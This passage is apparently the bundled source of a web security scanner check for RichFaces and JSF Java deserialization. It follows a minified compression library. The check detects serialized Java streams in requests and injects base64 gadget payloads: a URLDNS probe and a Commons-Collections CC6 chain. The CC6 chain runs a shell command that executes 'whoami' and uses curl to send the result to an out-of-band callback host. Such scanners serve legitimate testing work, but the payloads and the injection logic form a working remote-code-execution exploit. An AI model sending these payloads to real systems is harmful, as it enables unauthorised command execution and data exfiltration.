      pos += c & 15;
      if (pos > tbts) {
        if (noSt)
          err(0);
        break;
      }
      if (!c)
        err(2);
      if (sym < 256)
        buf[bt++] = sym;
      else if (sym == 256) {
        lpos = pos, lm = null;
        break;
      } else {
        var add = sym - 254;
        if (sym > 264) {
          var i = sym - 257, b = fleb[i];
          add = bits(dat, pos, (1 << b) - 1) + fl[i];
          pos += b;
        }
        var d = dm[bits16(dat, pos) & dms], dsym = d >> 4;
        if (!d)
          err(3);
        pos += d & 15;
        var dt = fd[dsym];
        if (dsym > 3) {
          var b = fdeb[dsym];
          dt += bits16(dat, pos) & (1 << b) - 1, pos += b;
        }
        if (pos > tbts) {
          if (noSt)
            err(0);
          break;
        }
        if (resize)
          cbuf(bt + 131072);
        var end = bt + add;
        if (bt < dt) {
          var shift = dl - dt, dend = Math.min(dt, end);
          if (shift + bt < 0)
            err(3);
          for (; bt < dend; ++bt)
            buf[bt] = dict[shift + bt];
        }
        for (; bt < end; ++bt)
          buf[bt] = buf[bt - dt];
      }
    }
    st.l = lm, st.p = lpos, st.b = bt, st.f = final;
    if (lm)
      final = 1, st.m = lbt, st.d = dm, st.n = dbt;
  } while (!final);
  return bt != buf.length && noBuf ? slc(buf, 0, bt) : buf.subarray(0, bt);
};
var wbits = function(d, p, v) {
  v <<= p & 7;
  var o = p / 8 | 0;
  d[o] |= v;
  d[o + 1] |= v >> 8;
};
var wbits16 = function(d, p, v) {
  v <<= p & 7;
  var o = p / 8 | 0;
  d[o] |= v;
  d[o + 1] |= v >> 8;
  d[o + 2] |= v >> 16;
};
var hTree = function(d, mb) {
  var t = [];
  for (var i = 0; i < d.length; ++i) {
    if (d[i])
      t.push({ s: i, f: d[i] });
  }
  var s = t.length;
  var t2 = t.slice();
  if (!s)
    return { t: et, l: 0 };
  if (s == 1) {
    var v = new u8(t[0].s + 1);
    v[t[0].s] = 1;
    return { t: v, l: 1 };
  }
  t.sort(function(a, b) {
    return a.f - b.f;
  });
  t.push({ s: -1, f: 25001 });
  var l = t[0], r = t[1], i0 = 0, i1 = 1, i2 = 2;
  t[0] = { s: -1, f: l.f + r.f, l, r };
  while (i1 != s - 1) {
    l = t[t[i0].f < t[i2].f ? i0++ : i2++];
    r = t[i0 != i1 && t[i0].f < t[i2].f ? i0++ : i2++];
    t[i1++] = { s: -1, f: l.f + r.f, l, r };
  }
  var maxSym = t2[0].s;
  for (var i = 1; i < s; ++i) {
    if (t2[i].s > maxSym)
      maxSym = t2[i].s;
  }
  var tr = new u16(maxSym + 1);
  var mbt = ln(t[i1 - 1], tr, 0);
  if (mbt > mb) {
    var i = 0, dt = 0;
    var lft = mbt - mb, cst = 1 << lft;
    t2.sort(function(a, b) {
      return tr[b.s] - tr[a.s] || a.f - b.f;
    });
    for (; i < s; ++i) {
      var i2_1 = t2[i].s;
      if (tr[i2_1] > mb) {
        dt += cst - (1 << mbt - tr[i2_1]);
        tr[i2_1] = mb;
      } else
        break;
    }
    dt >>= lft;
    while (dt > 0) {
      var i2_2 = t2[i].s;
      if (tr[i2_2] < mb)
        dt -= 1 << mb - tr[i2_2]++ - 1;
      else
        ++i;
    }
    for (; i >= 0 && dt; --i) {
      var i2_3 = t2[i].s;
      if (tr[i2_3] == mb) {
        --tr[i2_3];
        ++dt;
      }
    }
    mbt = mb;
  }
  return { t: new u8(tr), l: mbt };
};
var ln = function(n, l, d) {
  return n.s == -1 ? Math.max(ln(n.l, l, d + 1), ln(n.r, l, d + 1)) : l[n.s] = d;
};
var lc = function(c) {
  var s = c.length;
  while (s && !c[--s])
    ;
  var cl = new u16(++s);
  var cli = 0, cln = c[0], cls = 1;
  var w = function(v) {
    cl[cli++] = v;
  };
  for (var i = 1; i <= s; ++i) {
    if (c[i] == cln && i != s)
      ++cls;
    else {
      if (!cln && cls > 2) {
        for (; cls > 138; cls -= 138)
          w(32754);
        if (cls > 2) {
          w(cls > 10 ? cls - 11 << 5 | 28690 : cls - 3 << 5 | 12305);
          cls = 0;
        }
      } else if (cls > 3) {
        w(cln), --cls;
        for (; cls > 6; cls -= 6)
          w(8304);
        if (cls > 2)
          w(cls - 3 << 5 | 8208), cls = 0;
      }
      while (cls--)
        w(cln);
      cls = 1;
      cln = c[i];
    }
  }
  return { c: cl.subarray(0, cli), n: s };
};
var clen = function(cf, cl) {
  var l = 0;
  for (var i = 0; i < cl.length; ++i)
    l += cf[i] * cl[i];
  return l;
};
var wfblk = function(out, pos, dat) {
  var s = dat.length;
  var o = shft(pos + 2);
  out[o] = s & 255;
  out[o + 1] = s >> 8;
  out[o + 2] = out[o] ^ 255;
  out[o + 3] = out[o + 1] ^ 255;
  for (var i = 0; i < s; ++i)
    out[o + i + 4] = dat[i];
  return (o + 4 + s) * 8;
};
var wblk = function(dat, out, final, syms, lf, df, eb, li, bs, bl, p) {
  wbits(out, p++, final);
  ++lf[256];
  var _a2 = hTree(lf, 15), dlt = _a2.t, mlb = _a2.l;
  var _b2 = hTree(df, 15), ddt = _b2.t, mdb = _b2.l;
  var _c = lc(dlt), lclt = _c.c, nlc = _c.n;
  var _d = lc(ddt), lcdt = _d.c, ndc = _d.n;
  var lcfreq = new u16(19);
  for (var i = 0; i < lclt.length; ++i)
    ++lcfreq[lclt[i] & 31];
  for (var i = 0; i < lcdt.length; ++i)
    ++lcfreq[lcdt[i] & 31];
  var _e = hTree(lcfreq, 7), lct = _e.t, mlcb = _e.l;
  var nlcc = 19;
  for (; nlcc > 4 && !lct[clim[nlcc - 1]]; --nlcc)
    ;
  var flen = bl + 5 << 3;
  var ftlen = clen(lf, flt) + clen(df, fdt) + eb;
  var dtlen = clen(lf, dlt) + clen(df, ddt) + eb + 14 + 3 * nlcc + clen(lcfreq, lct) + 2 * lcfreq[16] + 3 * lcfreq[17] + 7 * lcfreq[18];
  if (bs >= 0 && flen <= ftlen && flen <= dtlen)
    return wfblk(out, p, dat.subarray(bs, bs + bl));
  var lm, ll, dm, dl;
  wbits(out, p, 1 + (dtlen < ftlen)), p += 2;
  if (dtlen < ftlen) {
    lm = hMap(dlt, mlb, 0), ll = dlt, dm = hMap(ddt, mdb, 0), dl = ddt;
    var llm = hMap(lct, mlcb, 0);
    wbits(out, p, nlc - 257);
    wbits(out, p + 5, ndc - 1);
    wbits(out, p + 10, nlcc - 4);
    p += 14;
    for (var i = 0; i < nlcc; ++i)
      wbits(out, p + 3 * i, lct[clim[i]]);
    p += 3 * nlcc;
    var lcts = [lclt, lcdt];
    for (var it = 0; it < 2; ++it) {
      var clct = lcts[it];
      for (var i = 0; i < clct.length; ++i) {
        var len = clct[i] & 31;
        wbits(out, p, llm[len]), p += lct[len];
        if (len > 15)
          wbits(out, p, clct[i] >> 5 & 127), p += clct[i] >> 12;
      }
    }
  } else {
    lm = flm, ll = flt, dm = fdm, dl = fdt;
  }
  for (var i = 0; i < li; ++i) {
    var sym = syms[i];
    if (sym > 255) {
      var len = sym >> 18 & 31;
      wbits16(out, p, lm[len + 257]), p += ll[len + 257];
      if (len > 7)
        wbits(out, p, sym >> 23 & 31), p += fleb[len];
      var dst = sym & 31;
      wbits16(out, p, dm[dst]), p += dl[dst];
      if (dst > 3)
        wbits16(out, p, sym >> 5 & 8191), p += fdeb[dst];
    } else {
      wbits16(out, p, lm[sym]), p += ll[sym];
    }
  }
  wbits16(out, p, lm[256]);
  return p + ll[256];
};
var deo = /* @__PURE__ */ new i32([65540, 131080, 131088, 131104, 262176, 1048704, 1048832, 2114560, 2117632]);
var et = /* @__PURE__ */ new u8(0);
var dflt = function(dat, lvl, plvl, pre, post, st) {
  var s = st.z || dat.length;
  var o = new u8(pre + s + 5 * (1 + Math.ceil(s / 7e3)) + post);
  var w = o.subarray(pre, o.length - post);
  var lst = st.l;
  var pos = (st.r || 0) & 7;
  if (lvl) {
    if (pos)
      w[0] = st.r >> 3;
    var opt = deo[lvl - 1];
    var n = opt >> 13, c = opt & 8191;
    var msk_1 = (1 << plvl) - 1;
    var prev = st.p || new u16(32768), head = st.h || new u16(msk_1 + 1);
    var bs1_1 = Math.ceil(plvl / 3), bs2_1 = 2 * bs1_1;
    var hsh = function(i2) {
      return (dat[i2] ^ dat[i2 + 1] << bs1_1 ^ dat[i2 + 2] << bs2_1) & msk_1;
    };
    var syms = new i32(25e3);
    var lf = new u16(288), df = new u16(32);
    var lc_1 = 0, eb = 0, i = st.i || 0, li = 0, wi = st.w || 0, bs = 0;
    for (; i + 2 < s; ++i) {
      var hv = hsh(i);
      var imod = i & 32767, pimod = head[hv];
      prev[imod] = pimod;
      head[hv] = imod;
      if (wi <= i) {
        var rem = s - i;
        if ((lc_1 > 7e3 || li > 24576) && (rem > 423 || !lst)) {
          pos = wblk(dat, w, 0, syms, lf, df, eb, li, bs, i - bs, pos);
          li = lc_1 = eb = 0, bs = i;
          for (var j = 0; j < 286; ++j)
            lf[j] = 0;
          for (var j = 0; j < 30; ++j)
            df[j] = 0;
        }
        var l = 2, d = 0, ch_1 = c, dif = imod - pimod & 32767;
        if (rem > 2 && hv == hsh(i - dif)) {
          var maxn = Math.min(n, rem) - 1;
          var maxd = Math.min(32767, i);
          var ml = Math.min(258, rem);
          while (dif <= maxd && --ch_1 && imod != pimod) {
            if (dat[i + l] == dat[i + l - dif]) {
              var nl = 0;
              for (; nl < ml && dat[i + nl] == dat[i + nl - dif]; ++nl)
                ;
              if (nl > l) {
                l = nl, d = dif;
                if (nl > maxn)
                  break;
                var mmd = Math.min(dif, nl - 2);
                var md = 0;
                for (var j = 0; j < mmd; ++j) {
                  var ti = i - dif + j & 32767;
                  var pti = prev[ti];
                  var cd = ti - pti & 32767;
                  if (cd > md)
                    md = cd, pimod = ti;
                }
              }
            }
            imod = pimod, pimod = prev[imod];
            dif += imod - pimod & 32767;
          }
        }
        if (d) {
          syms[li++] = 268435456 | revfl[l] << 18 | revfd[d];
          var lin = revfl[l] & 31, din = revfd[d] & 31;
          eb += fleb[lin] + fdeb[din];
          ++lf[257 + lin];
          ++df[din];
          wi = i + l;
          ++lc_1;
        } else {
          syms[li++] = dat[i];
          ++lf[dat[i]];
        }
      }
    }
    for (i = Math.max(i, wi); i < s; ++i) {
      syms[li++] = dat[i];
      ++lf[dat[i]];
    }
    pos = wblk(dat, w, lst, syms, lf, df, eb, li, bs, i - bs, pos);
    if (!lst) {
      st.r = pos & 7 | w[pos / 8 | 0] << 3;
      pos -= 7;
      st.h = head, st.p = prev, st.i = i, st.w = wi;
    }
  } else {
    for (var i = st.w || 0; i < s + lst; i += 65535) {
      var e = i + 65535;
      if (e >= s) {
        w[pos / 8 | 0] = lst;
        e = s;
      }
      pos = wfblk(w, pos + 1, dat.subarray(i, e));
    }
    st.i = s;
  }
  return slc(o, 0, pre + shft(pos) + post);
};
var crct = /* @__PURE__ */ function() {
  var t = new Int32Array(256);
  for (var i = 0; i < 256; ++i) {
    var c = i, k = 9;
    while (--k)
      c = (c & 1 && -306674912) ^ c >>> 1;
    t[i] = c;
  }
  return t;
}();
var crc = function() {
  var c = -1;
  return {
    p: function(d) {
      var cr = c;
      for (var i = 0; i < d.length; ++i)
        cr = crct[cr & 255 ^ d[i]] ^ cr >>> 8;
      c = cr;
    },
    d: function() {
      return ~c;
    }
  };
};
var dopt = function(dat, opt, pre, post, st) {
  if (!st) {
    st = { l: 1 };
    if (opt.dictionary) {
      var dict = opt.dictionary.subarray(-32768);
      var newDat = new u8(dict.length + dat.length);
      newDat.set(dict);
      newDat.set(dat, dict.length);
      dat = newDat;
      st.w = dict.length;
    }
  }
  return dflt(dat, opt.level == null ? 6 : opt.level, opt.mem == null ? st.l ? Math.ceil(Math.max(8, Math.min(13, Math.log(dat.length))) * 1.5) : 20 : 12 + opt.mem, pre, post, st);
};
var wbytes = function(d, b, v) {
  for (; v; ++b)
    d[b] = v, v >>>= 8;
};
var gzh = function(c, o) {
  var fn = o.filename;
  c[0] = 31, c[1] = 139, c[2] = 8, c[8] = o.level < 2 ? 4 : o.level == 9 ? 2 : 0, c[9] = 3;
  if (o.mtime != 0)
    wbytes(c, 4, Math.floor(new Date(o.mtime || Date.now()) / 1e3));
  if (fn) {
    c[3] = 8;
    for (var i = 0; i <= fn.length; ++i)
      c[i + 10] = fn.charCodeAt(i);
  }
};
var gzs = function(d) {
  if (d[0] != 31 || d[1] != 139 || d[2] != 8)
    err(6, "invalid gzip data");
  var flg = d[3];
  var st = 10;
  if (flg & 4)
    st += (d[10] | d[11] << 8) + 2;
  for (var zs = (flg >> 3 & 1) + (flg >> 4 & 1); zs > 0; zs -= !d[st++])
    ;
  return st + (flg & 2);
};
var gzhl = function(o) {
  return 10 + (o.filename ? o.filename.length + 1 : 0);
};
function deflateSync(data, opts) {
  return dopt(data, opts || {}, 0, 0);
}
var Inflate = /* @__PURE__ */ function() {
  function Inflate2(opts, cb) {
    if (typeof opts == "function")
      cb = opts, opts = {};
    this.ondata = cb;
    var dict = opts && opts.dictionary && opts.dictionary.subarray(-32768);
    this.s = { i: 0, b: dict ? dict.length : 0 };
    this.o = new u8(32768);
    this.p = new u8(0);
    if (dict)
      this.o.set(dict);
  }
  Inflate2.prototype.e = function(c) {
    if (!this.ondata)
      err(5);
    if (this.d)
      err(4);
    if (!this.p.length)
      this.p = c;
    else if (c.length) {
      var n = new u8(this.p.length + c.length);
      n.set(this.p), n.set(c, this.p.length), this.p = n;
    }
  };
  Inflate2.prototype.c = function(final) {
    this.s.i = +(this.d = final || false);
    var bts = this.s.b;
    var dt = inflt(this.p, this.s, this.o);
    this.ondata(slc(dt, bts, this.s.b), this.d);
    this.o = slc(dt, this.s.b - 32768), this.s.b = this.o.length;
    this.p = slc(this.p, this.s.p / 8 | 0), this.s.p &= 7;
  };
  Inflate2.prototype.push = function(chunk, final) {
    this.e(chunk), this.c(final);
  };
  return Inflate2;
}();
function gzipSync(data, opts) {
  if (!opts)
    opts = {};
  var c = crc(), l = data.length;
  c.p(data);
  var d = dopt(data, opts, gzhl(opts), 8), s = d.length;
  return gzh(d, opts), wbytes(d, s - 8, c.d()), wbytes(d, s - 4, l), d;
}
var Gunzip = /* @__PURE__ */ function() {
  function Gunzip2(opts, cb) {
    this.v = 1;
    this.r = 0;
    Inflate.call(this, opts, cb);
  }
  Gunzip2.prototype.push = function(chunk, final) {
    Inflate.prototype.e.call(this, chunk);
    this.r += chunk.length;
    if (this.v) {
      var p = this.p.subarray(this.v - 1);
      var s = p.length > 3 ? gzs(p) : 4;
      if (s > p.length) {
        if (!final)
          return;
      } else if (this.v > 1 && this.onmember) {
        this.onmember(this.r - p.length);
      }
      this.p = p.subarray(s), this.v = 0;
    }
    Inflate.prototype.c.call(this, final);
    if (this.s.f && !this.s.l && !final) {
      this.v = shft(this.s.p) + 9;
      this.s = { i: 0 };
      this.o = new u8(0);
      this.push(new u8(0), final);
    }
  };
  return Gunzip2;
}();
var td = typeof TextDecoder != "undefined" && /* @__PURE__ */ new TextDecoder();
var tds = 0;
try {
  td.decode(et, { stream: true });
  tds = 1;
} catch (e) {
}

// packages/backend/src/checks/richfaces/codec.ts
function encodeRichFacesData(stream, padding = "keep") {
  const encoded = bytesToBase64(deflateSync(stream)).replaceAll("+", "-").replaceAll("/", ".").replaceAll("=", "_");
  return padding === "strip" ? encoded.replace(/_+$/g, "") : encoded;
}
function decodeGzipJavaStream(value) {
  try {
    const compressed = base64ToBytes(value.replace(/ /g, "+"));
    if (compressed.length < 18 || compressed.length > 2e5) return false;
    const chunks = [];
    let size = 0;
    const gunzip = new Gunzip((chunk) => {
      size += chunk.length;
      if (size > 1e6) throw new Error("GZIP output exceeds safety limit");
      chunks.push(chunk);
    });
    gunzip.push(compressed, true);
    const raw = concatBytes(chunks);
    return raw.length >= 8 && bytesToHex(raw.subarray(0, 4)) === "aced0005";
  } catch {
    return false;
  }
}
function decodeJavaStream(value) {
  try {
    const raw = base64ToBytes(value.replace(/ /g, "+"));
    return raw.length >= 8 && bytesToHex(raw.subarray(0, 4)) === "aced0005";
  } catch {
    return false;
  }
}

// packages/backend/src/checks/richfaces/java-probes.ts
var URLDNS_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IADGphdmEubmV0LlVSTJYlNzYa/ORyAwAHSQAIaGFzaENvZGVJAARwb3J0TAAJYXV0aG9yaXR5dAASTGphdmEvbGFuZy9TdHJpbmc7TAAEZmlsZXEAfgADTAAEaG9zdHEAfgADTAAIcHJvdG9jb2xxAH4AA0wAA3JlZnEAfgADeHD//////////3QAIXByb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHQAAHEAfgAFdAAEaHR0cHB4dAAoaHR0cDovL3Byb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHg=";
var CC6_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAXNyADRvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUuVGllZE1hcEVudHJ5iq3SmznBH9sCAAJMAANrZXl0ABJMamF2YS9sYW5nL09iamVjdDtMAANtYXB0AA9MamF2YS91dGlsL01hcDt4cHQAA2Zvb3NyACpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMubWFwLkxhenlNYXBu5ZSCnnkQlAMAAUwAB2ZhY3Rvcnl0ACxMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwc3IAOm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5DaGFpbmVkVHJhbnNmb3JtZXIwx5fsKHqXBAIAAVsADWlUcmFuc2Zvcm1lcnN0AC1bTG9yZy9hcGFjaGUvY29tbW9ucy9jb2xsZWN0aW9ucy9UcmFuc2Zvcm1lcjt4cHVyAC1bTG9yZy9hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5UcmFuc2Zvcm1lcju9Virx2DQYmQIAAHhwAAAABXNyADtvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuQ29uc3RhbnRUcmFuc2Zvcm1lclh2kBFBArGUAgABTAAJaUNvbnN0YW50cQB+AAN4cHZyABFqYXZhLmxhbmcuUnVudGltZQAAAAAAAAAAAAAAeHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zvcm1lcofo/2t7fM44AgADWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7TAALaU1ldGhvZE5hbWV0ABJMamF2YS9sYW5nL1N0cmluZztbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNzO3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAnQACmdldFJ1bnRpbWV1cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAB0AAlnZXRNZXRob2R1cQB+ABsAAAACdnIAEGphdmEubGFuZy5TdHJpbmeg8KQ4ejuzQgIAAHhwdnEAfgAbc3EAfgATdXEAfgAYAAAAAnB1cQB+ABgAAAAAdAAGaW52b2tldXEAfgAbAAAAAnZyABBqYXZhLmxhbmcuT2JqZWN0AAAAAAAAAAAAAAB4cHZxAH4AGHNxAH4AE3VyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAF0AF1zaCAtYyB1PSQod2hvYW1pKTtjdXJsJHtJRlN9LS1tYXgtdGltZSR7SUZTfTUke0lGU31odHRwOi8vJHUucmNlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZC90AARleGVjdXEAfgAbAAAAAXEAfgAgc3EAfgAPc3IAEWphdmEubGFuZy5JbnRlZ2VyEuKgpPeBhzgCAAFJAAV2YWx1ZXhyABBqYXZhLmxhbmcuTnVtYmVyhqyVHQuU4IsCAAB4cAAAAAFzcgARamF2YS51dGlsLkhhc2hNYXAFB9rBwxZg0QMAAkYACmxvYWRGYWN0b3JJAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAAAQAAAAAHh4eA==";
var OLD_HOST = "probe-placeholder.example.invalid";
var OLD_COMMAND = "sh -c u=$(whoami);curl${IFS}--max-time${IFS}5${IFS}http://$u.rce-placeholder.example.invalid/";
function replaceJavaUtf(bytes, oldValue, nextValue) {
  const oldBytes = latin1ToBytes(oldValue);
  const nextBytes = latin1ToBytes(nextValue);
  const at = indexOfBytes(bytes, oldBytes);
  if (at < 2 || bytes[at - 2] * 256 + bytes[at - 1] !== oldBytes.length) throw new Error("Java UTF field not found");
  const prefix = Uint8Array.from([nextBytes.length >> 8 & 255, nextBytes.length & 255]);
  return concatBytes([bytes.subarray(0, at - 2), prefix, nextBytes, bytes.subarray(at + oldBytes.length)]);
}
function assertHost(host) {
  if (!/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(host) || host.length > 220) throw new Error("Invalid callback host");
}
function urlDnsStream(host) {
  assertHost(host);
  let bytes = base64ToBytes(URLDNS_TEMPLATE);
  bytes = replaceJavaUtf(bytes, `http://${OLD_HOST}`, `http://${host}`);
  bytes = replaceJavaUtf(bytes, OLD_HOST, host);
  if (indexOfBytes(bytes, latin1ToBytes(OLD_HOST)) !== -1) throw new Error("URLDNS placeholder remains");
  return bytes;
}
function rceStream(host, outputLabel) {
  assertHost(host);
  if (outputLabel !== "whoami") throw new Error("Only the whoami proof is allowed");
  if (outputLabel.length > 40) throw new Error("Invalid output label");
  const outputHost = `${outputLabel}.${host}`;
  const replacement = `sh -c u=$(whoami);curl\${IFS}--max-time\${IFS}5\${IFS}http://${host}/;u=$(printf\${IFS}%s\${IFS}"$u"|tr\${IFS}-cd\${IFS}a-zA-Z0-9-|head\${IFS}-c\${IFS}40);test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://${outputHost}/`;
  const bytes = replaceJavaUtf(base64ToBytes(CC6_TEMPLATE), OLD_COMMAND, replacement);
  if (indexOfBytes(bytes, latin1ToBytes("rce-placeholder.example.invalid")) !== -1) throw new Error("CC6 placeholder remains");
  return bytes;
}
function encodeCandidate(candidate, stream) {
  if (candidate.kind === "richfaces-data") return encodeRichFacesData(stream, "keep");
  if (candidate.kind === "jsf-tree") return bytesToBase64(gzipSync(stream));
  return bytesToBase64(stream);
}
function buildUrlDnsProbe(candidate, host) {
  return { payload: encodeCandidate(candidate, urlDnsStream(host)), kind: candidate.kind };
}
function buildCc6Probe(candidate, host, outputLabel = "whoami") {
  return { payload: encodeCandidate(candidate, rceStream(host, outputLabel)), kind: candidate.kind };
}

// packages/backend/src/checks/richfaces/jsf.ts
async function freshJsfState(context) {
  const request = context.target.request;
  const originalBody = request.getBody()?.toText();
  if (request.getMethod().toUpperCase() !== "POST" || !originalBody) return;
  const original = new URLSearchParams(originalBody);
  if (!original.has("jsf_tree_64") || !original.has("jsf_state_64") || !original.has("jsf_viewid")) return;
  const referrer = request.getHeader("Referer")?.[0];
  if (!referrer) return;
  const page = new URL(referrer, request.getUrl());
  if (page.origin !== new URL(request.getUrl()).origin) return;
  const spec = request.toSpec();
  spec.setMethod("GET");
  spec.setPath(page.pathname);
  spec.setQuery(page.search.slice(1));
  const { response } = await context.sdk.requests.send(spec);
  if (response?.getCode() !== 200) return;
  const html = response.getBody()?.toText() ?? "";
  if (html.length > 2e6) return;
  const match = html.match(/<form\b[^>]*>([\s\S]*?)<\/form\s*>/i);
  if (!match) return;
  const fields = new URLSearchParams(originalBody);
  for (const name of ["jsf_tree_64", "jsf_state_64", "jsf_viewid"]) {
    const input = match[1].match(new RegExp(`<input\\b[^>]*name=["']${name}["'][^>]*>`, "i"))?.[0];
    const value = input?.match(/value=["']([^"']*)["']/i)?.[1];
    if (value === void 0) return;
    fields.set(name, value);
  }
  return fields.toString();
}

// packages/backend/src/checks/richfaces/index.ts
function detectCandidates(context) {
  const { request } = context.target;
  const path = request.getPath();
  const candidates = [];
  if (/\/DATA\//i.test(path) || /\/faces\/a4j_\d|\/a4j\/s\/|org\.(?:ajax4jsf|richfaces)\./i.test(path)) {
    candidates.push({ kind: "richfaces-data", location: { source: "path" } });
  }
  const sources = [{ source: "query", params: new URLSearchParams(request.getQuery()) }];
  const contentType = request.getHeader("Content-Type")?.[0] ?? "";
  if (/^application\/x-www-form-urlencoded\b/i.test(contentType) && request.getBody()) {
    sources.push({ source: "form", params: new URLSearchParams(request.getBody().toText()) });
  }
  for (const { source, params } of sources) {
    const paired = decodeJavaStream(params.get("incluirUsuarioForm:_id247") ?? "") && decodeJavaStream(params.get("incluirUsuarioForm:_id250") ?? "");
    for (const [name, value] of params) {
      if (name.toLowerCase() === "jsf_tree_64" && decodeGzipJavaStream(value)) {
        candidates.push({ kind: "jsf-tree", location: { source, name } });
      } else if (decodeJavaStream(value)) {
        if (paired && name === "incluirUsuarioForm:_id250") continue;
        candidates.push({ kind: "java-stream", location: { source, name, ...paired && name === "incluirUsuarioForm:_id247" ? { pairedName: "incluirUsuarioForm:_id250" } : {} } });
      }
    }
  }
  return candidates;
}
function probeSpec(context, candidate, payload, freshBody, cacheBuster) {
  const { request } = context.target;
  const spec = request.toSpec();
  if (candidate.kind === "richfaces-data") {
    const beforeData = request.getPath().replace(/\/DATA\/.*$/i, "").replace(/\/$/, "");
    spec.setPath(`${beforeData}/DATA/${payload}`);
    const params = new URLSearchParams(request.getQuery());
    if (cacheBuster) params.set("rf", cacheBuster.split(".")[0]);
    spec.setQuery(params.toString());
    return spec;
  }
  const location = candidate.location;
  if (location.source === "query") {
    const params = new URLSearchParams(request.getQuery());
    params.set(location.name, payload);
    spec.setQuery(params.toString());
  } else {
    const params = new URLSearchParams(freshBody ?? request.getBody()?.toText() ?? "");
    params.set(location.name, payload);
    if (location.pairedName) params.set(location.pairedName, payload);
    spec.setBody(params.toString(), { updateContentLength: true });
  }
  spec.setHeader("X-Offensia-Probe", "richfaces");
  return spec;
}
function requiresFreshState(candidate, context) {
  const body = context.target.request.getBody()?.toText() ?? "";
  return candidate.kind === "jsf-tree" && candidate.location?.source === "form" && context.target.request.getMethod().toUpperCase() === "POST" && body.includes("jsf_tree_64") && body.includes("jsf_state_64") && body.includes("jsf_viewid");
}
function createRichFacesCheck(providerFactory = createOobProvider) {
  return defineCheck(({ step }) => {
    step("findCandidates", (state, context) => {
      const candidates = detectCandidates(context);
      if (candidates.length === 0) return done({ state });
      return continueWith({ nextStep: "healthCheck", state: { ...state, candidates, currentCandidateIndex: 0, host: "" } });
    });
    step("healthCheck", async (state, context) => {
      const provider = await providerFactory(context.config.motor.oob);
      if (!await provider.healthCheck(provider.zone)) return done({ state });
      return continueWith({ nextStep: "urlDnsProbe", state: { ...state, host: provider.createUniqueHost("richfaces", "richfaces") } });
    });
    step("urlDnsProbe", async (state, context) => {
      const candidate = state.candidates[state.currentCandidateIndex];
      if (!candidate) return done({ state });
      const provider = await providerFactory(context.config.motor.oob);
      const freshBody = requiresFreshState(candidate, context) ? await freshJsfState(context) : void 0;
      if (requiresFreshState(candidate, context) && !freshBody) return done({ state });
      const probe = buildUrlDnsProbe(candidate, state.host);
      const { request } = await context.sdk.requests.send(probeSpec(context, candidate, probe.payload, freshBody, state.host));
      const zone = provider.zone;
      const events = await pollEventsSince(provider, context.config.motor.oob, zone, Date.now() - 5e3, (event) => event.hostname === state.host);
      if (events.length === 0) return done({ state });
      const finding = {
        name: `Java deserialization confirmed by OOB in ${candidate.kind}`,
        description: `The unique URLDNS callback ${state.host} confirms deserialization. This is not proof of RCE.

Request ID: ${request.getId()}`,
        severity: Severity.HIGH,
        validationStatus: "validated",
        correlation: { requestID: request.getId(), locations: [] }
      };
      await highlightRequest({ sdk: context.sdk, request, checkID: "richfaces-deserialization", title: finding.name, validationStatus: "validated", color: "#f97316" });
      if (context.config.motor.lab.enabled && context.config.motor.lab.allowCommandProof) {
        return continueWith({ nextStep: "cc6Probe", state, findings: [finding] });
      }
      return done({ findings: [finding], state });
    });
    step("cc6Probe", async (state, context) => {
      const candidate = state.candidates[state.currentCandidateIndex];
      const provider = await providerFactory(context.config.motor.oob);
      const zone = provider.zone;
      const markerHost = provider.createUniqueHost("rce", "richfaces");
      const probe = buildCc6Probe(candidate, markerHost, "whoami");
      const freshBody = requiresFreshState(candidate, context) ? await freshJsfState(context) : void 0;
      if (requiresFreshState(candidate, context) && !freshBody) return done({ state });
      const { request } = await context.sdk.requests.send(probeSpec(context, candidate, probe.payload, freshBody, markerHost));
      const events = await pollEventsSince(
        provider,
        context.config.motor.oob,
        zone,
        Date.now() - 5e3,
        (event) => event.hostname === markerHost || event.hostname === `whoami.${markerHost}`
      );
      const marker = events.some((event) => event.hostname === markerHost);
      const output = events.some((event) => event.hostname === `whoami.${markerHost}`);
      if (!marker || !output) return done({ state });
      const finding = {
        name: `RCE confirmed by CC6 in ${candidate.kind}`,
        description: `The CC6 marker ${markerHost} and a sanitized whoami callback were observed, confirming command execution.

Request ID: ${request.getId()}`,
        severity: Severity.CRITICAL,
        validationStatus: "exploitable",
        correlation: { requestID: request.getId(), locations: [] }
      };
      await highlightRequest({ sdk: context.sdk, request, checkID: "richfaces-rce", title: finding.name, validationStatus: "exploitable", color: "#dc2626" });
      return done({ findings: [finding], state });
    });
    return {
      metadata: {
        id: "richfaces-deserialization",
        name: "RichFaces and Java Deserialization",
        description: "Validates RichFaces /DATA/, JSF and Java streams with URLDNS and optional CC6 proof",
        type: "active",
